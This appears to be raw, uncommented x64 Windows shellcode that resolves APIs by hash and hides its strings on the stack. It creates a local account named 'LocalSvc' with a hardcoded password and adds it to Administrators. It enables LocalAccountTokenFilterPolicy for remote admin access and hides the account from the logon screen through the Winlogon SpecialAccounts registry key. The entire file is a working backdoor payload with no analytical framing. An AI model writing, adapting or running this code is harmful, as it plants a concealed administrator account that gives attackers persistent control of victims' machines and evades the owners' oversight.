start:
    cld
    push rbp
    push rbx
    push rdi
    push rsi
    push r12
    push r13
    push r14
    push r15
    mov rbp, rsp
    sub rsp, 4096
    and rsp, 0xFFFFFFFFFFFFFFF0

resolve_kernel32:
    mov rcx, 0x60
    mov r8, qword ptr gs:[rcx]
    mov rdi, [r8 + 0x18]
    mov rdi, [rdi + 0x30]

search_kernel32:
    mov rbx, [rdi + 0x10]
    mov rsi, [rdi + 0x40]
    mov rdi, [rdi]

    cmp byte ptr [rsi + 24], 0
    jne search_kernel32

    mov dl, 0x4b
    cmp byte ptr [rsi], dl
    jne search_kernel32

    mov r12, rbx

    mov rcx, r12
    mov r8d, 0xec0e4e8e
    call lookup_api
    mov [rbp - 8], rax

    mov rcx, r12
    mov r8d, 0x7c0dfcaa
    call lookup_api
    mov [rbp - 72], rax

load_netapi32:
    mov rax, 0x323369706174656e
    mov [rbp - 512], rax
    mov eax, 0x6c6c642e
    mov [rbp - 504], eax
    mov byte ptr [rbp - 500], 0

    lea rcx, [rbp - 512]
    sub rsp, 32
    call [rbp - 8]
    add rsp, 32

    test rax, rax
    jz done

    mov r13, rax

    mov rax, 0x417265735574654e
    mov [rbp - 512], rax
    mov word ptr [rbp - 504], 0x6464
    mov byte ptr [rbp - 502], 0

    mov rcx, r13
    lea rdx, [rbp - 512]
    sub rsp, 32
    call [rbp - 72]
    add rsp, 32
    mov [rbp - 16], rax

    mov rax, 0x6c61636f4c74654e
    mov [rbp - 512], rax
    mov rax, 0x64644170756f7247
    mov [rbp - 504], rax
    mov rax, 0x00737265626d654d
    mov [rbp - 496], rax

    mov rcx, r13
    lea rdx, [rbp - 512]
    sub rsp, 32
    call [rbp - 72]
    add rsp, 32
    mov [rbp - 24], rax

load_advapi32:
    mov rax, 0x3233697061766461
    mov [rbp - 512], rax
    mov eax, 0x6c6c642e
    mov [rbp - 504], eax
    mov byte ptr [rbp - 500], 0

    lea rcx, [rbp - 512]
    sub rsp, 32
    call [rbp - 8]
    add rsp, 32

    test rax, rax
    jz done

    mov r14, rax

    mov rcx, r14
    mov r8d, 0x8b64e6b4
    call lookup_api
    mov [rbp - 32], rax

    mov rcx, r14
    mov r8d, 0x2d1c9add
    call lookup_api
    mov [rbp - 40], rax

    mov rcx, r14
    mov r8d, 0x35e273e6
    call lookup_api
    mov [rbp - 48], rax

build_wide_strings:
    mov rax, 0x00610063006f004c
    mov [rbp - 256], rax
    mov rax, 0x006300760053006c
    mov [rbp - 248], rax
    mov word ptr [rbp - 240], 0

    mov rax, 0x0032006e00640048
    mov [rbp - 320], rax
    mov rax, 0x00730064006f002d
    mov [rbp - 312], rax
    mov rax, 0x0031006e00630040
    mov [rbp - 304], rax
    mov eax, 0x00730061
    mov [rbp - 296], eax
    mov word ptr [rbp - 292], 0

    mov rax, 0x0069006d00640041
    mov [rbp - 384], rax
    mov rax, 0x007400730069006e
    mov [rbp - 376], rax
    mov rax, 0x006f007400610072
    mov [rbp - 368], rax
    mov eax, 0x00730072
    mov [rbp - 360], eax
    mov word ptr [rbp - 356], 0

build_user_info_1:
    lea rax, [rbp - 256]
    mov [rbp - 176], rax
    lea rax, [rbp - 320]
    mov [rbp - 168], rax
    mov dword ptr [rbp - 160], 0
    mov dword ptr [rbp - 156], 1
    mov qword ptr [rbp - 152], 0
    mov qword ptr [rbp - 144], 0
    mov dword ptr [rbp - 136], 0x10201
    mov dword ptr [rbp - 132], 0
    mov qword ptr [rbp - 128], 0

call_net_user_add:
    xor rcx, rcx
    mov edx, 1
    lea r8, [rbp - 176]
    xor r9, r9
    sub rsp, 32
    call [rbp - 16]
    add rsp, 32

add_to_administrators:
    lea rax, [rbp - 256]
    mov [rbp - 184], rax

    xor rcx, rcx
    lea rdx, [rbp - 384]
    mov r8d, 3
    lea r9, [rbp - 184]
    sub rsp, 48
    mov qword ptr [rsp + 32], 1
    call [rbp - 24]
    add rsp, 48

reg_token_filter:
    mov rax, 0x4552415754464f53
    mov [rbp - 512], rax
    mov rax, 0x6f736f7263694d5c
    mov [rbp - 504], rax
    mov rax, 0x6f646e69575c7466
    mov [rbp - 496], rax
    mov rax, 0x65727275435c7377
    mov [rbp - 488], rax
    mov rax, 0x6f6973726556746e
    mov [rbp - 480], rax
    mov rax, 0x6963696c6f505c6e
    mov [rbp - 472], rax
    mov rax, 0x65747379535c7365
    mov [rbp - 464], rax
    mov byte ptr [rbp - 456], 0x6d
    mov byte ptr [rbp - 455], 0

    mov ecx, 0x80000002
    lea rdx, [rbp - 512]
    xor r8, r8
    xor r9, r9
    sub rsp, 80
    mov qword ptr [rsp + 32], 0
    mov qword ptr [rsp + 40], 2
    mov qword ptr [rsp + 48], 0
    lea rax, [rbp - 56]
    mov qword ptr [rsp + 56], rax
    mov qword ptr [rsp + 64], 0
    call [rbp - 32]
    add rsp, 80

    test eax, eax
    jnz reg_hide_user

    mov rax, 0x6363416c61636f4c
    mov [rbp - 512], rax
    mov rax, 0x656b6f54746e756f
    mov [rbp - 504], rax
    mov rax, 0x507265746c69466e
    mov [rbp - 496], rax
    mov eax, 0x63696c6f
    mov [rbp - 488], eax
    mov byte ptr [rbp - 484], 0x79
    mov byte ptr [rbp - 483], 0

    mov dword ptr [rbp - 64], 1

    mov rcx, [rbp - 56]
    lea rdx, [rbp - 512]
    xor r8, r8
    mov r9d, 4
    sub rsp, 48
    lea rax, [rbp - 64]
    mov qword ptr [rsp + 32], rax
    mov qword ptr [rsp + 40], 4
    call [rbp - 40]
    add rsp, 48

    mov rcx, [rbp - 56]
    sub rsp, 32
    call [rbp - 48]
    add rsp, 32

reg_hide_user:
    mov rax, 0x4552415754464f53
    mov [rbp - 512], rax
    mov rax, 0x6f736f7263694d5c
    mov [rbp - 504], rax
    mov rax, 0x6f646e69575c7466
    mov [rbp - 496], rax
    mov rax, 0x75435c544e207377
    mov [rbp - 488], rax
    mov rax, 0x726556746e657272
    mov [rbp - 480], rax
    mov rax, 0x6e69575c6e6f6973
    mov [rbp - 472], rax
    mov rax, 0x70535c6e6f676f6c
    mov [rbp - 464], rax
    mov rax, 0x6363416c61696365
    mov [rbp - 456], rax
    mov rax, 0x73555c73746e756f
    mov [rbp - 448], rax
    mov eax, 0x694c7265
    mov [rbp - 440], eax
    mov word ptr [rbp - 436], 0x7473
    mov byte ptr [rbp - 434], 0

    mov ecx, 0x80000002
    lea rdx, [rbp - 512]
    xor r8, r8
    xor r9, r9
    sub rsp, 80
    mov qword ptr [rsp + 32], 0
    mov qword ptr [rsp + 40], 2
    mov qword ptr [rsp + 48], 0
    lea rax, [rbp - 56]
    mov qword ptr [rsp + 56], rax
    mov qword ptr [rsp + 64], 0
    call [rbp - 32]
    add rsp, 80

    test eax, eax
    jnz done

    mov rax, 0x6376536c61636f4c
    mov [rbp - 512], rax
    mov byte ptr [rbp - 504], 0

    mov dword ptr [rbp - 64], 0

    mov rcx, [rbp - 56]
    lea rdx, [rbp - 512]
    xor r8, r8
    mov r9d, 4
    sub rsp, 48
    lea rax, [rbp - 64]
    mov qword ptr [rsp + 32], rax
    mov qword ptr [rsp + 40], 4
    call [rbp - 40]
    add rsp, 48

    mov rcx, [rbp - 56]
    sub rsp, 32
    call [rbp - 48]
    add rsp, 32

done:
    mov rsp, rbp
    pop r15
    pop r14
    pop r13
    pop r12
    pop rsi
    pop rdi
    pop rbx
    pop rbp
    ret

lookup_api:
    push rbx
    push rdi
    push rsi
    push r12

    mov rbx, rcx
    mov eax, [rbx + 0x3C]
    mov edi, [rbx + rax + 0x88]
    add rdi, rbx

    mov ecx, [rdi + 0x18]
    mov eax, [rdi + 0x20]
    add rax, rbx
    mov r12, rax

lookup_loop:
    jecxz lookup_fail
    dec ecx

    mov esi, [r12 + rcx * 4]
    add rsi, rbx

    xor eax, eax
    xor edx, edx
calc_hash:
    lodsb
    test al, al
    jz check_hash
    ror edx, 13
    add edx, eax
    jmp calc_hash

check_hash:
    cmp edx, r8d
    jne lookup_loop

    mov eax, [rdi + 0x24]
    add rax, rbx
    movzx ecx, word ptr [rax + rcx * 2]

    mov eax, [rdi + 0x1C]
    add rax, rbx
    mov eax, [rax + rcx * 4]
    add rax, rbx

    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret

lookup_fail:
    xor rax, rax
    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret
